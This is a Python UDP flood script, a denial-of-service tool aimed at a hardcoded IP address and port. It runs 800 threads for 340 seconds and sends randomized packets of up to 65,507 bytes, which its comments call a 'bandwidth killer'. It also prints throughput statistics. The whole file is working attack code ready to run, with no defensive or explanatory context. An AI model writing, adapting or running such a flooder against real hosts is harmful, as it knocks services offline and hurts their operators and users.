import socket, os, struct, random, time, threading

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 340
THREADS  = 800

MAGIC = bytes.fromhex("452ab70f")

# max UDP payload = 65507 bytes
# mix of big packets for bandwidth + small for pps
SIZES = [
    65507, 65507, 65507,   # max size — bandwidth killer
    32768, 32768,           # 32KB
    16384, 16384,           # 16KB
    8192,  8192,            # 8KB
    4096,                   # 4KB
    1400,                   # MTU edge
    512, 256, 128,          # medium
    9, 20, 34, 66, 125      # original small ones
]

PKTS = []
for _ in range(5000):
    sz   = random.choice(SIZES)
    seq  = struct.pack('>I', random.randint(0, 0xFFFFFF))
    # fill rest with random bytes up to sz
    body = os.urandom(max(0, sz - 8))
    pkt  = MAGIC + seq + body
    PKTS.append(pkt)

sent = 0
lock = threading.Lock()
stop = threading.Event()

def flood(tid):
    global sent
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # max send buffer — 64MB
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 64 * 1024 * 1024)
    sock.setblocking(False)
    sock.connect((TARGET, PORT))

    n     = len(PKTS)
    idx   = (tid * 137) % n
    local = 0

    while not stop.is_set():
        try:
            sock.send(PKTS[idx % n])
            local += 1
            idx   += 1
        except BlockingIOError:
            pass
        except:
            pass

    with lock:
        sent += local
    sock.close()

def stats():
    start = time.time()
    prev  = 0
    while not stop.is_set():
        time.sleep(10)
        cur     = sent
        elapsed = time.time() - start
        pps     = (cur - prev) / 10
        # bandwidth estimate
        avg_sz  = sum(SIZES) / len(SIZES)
        mbps    = (pps * avg_sz * 8) / 1_000_000
        prev    = cur
        print(f"[*] {elapsed:.0f}s | {cur:,} pkts | {pps:,.0f} pps | ~{mbps:.1f} Mbps", flush=True)

print(f"[*] {TARGET}:{PORT} | {DURATION}s | {THREADS} threads | max packet: 65507B", flush=True)

threading.Thread(target=stats, daemon=True).start()

threads = []
for i in range(THREADS):
    t = threading.Thread(target=flood, args=(i,), daemon=True)
    t.start()
    threads.append(t)

time.sleep(DURATION)
stop.set()

for t in threads:
    t.join(timeout=2)

print(f"[*] done — {sent:,} total", flush=True)
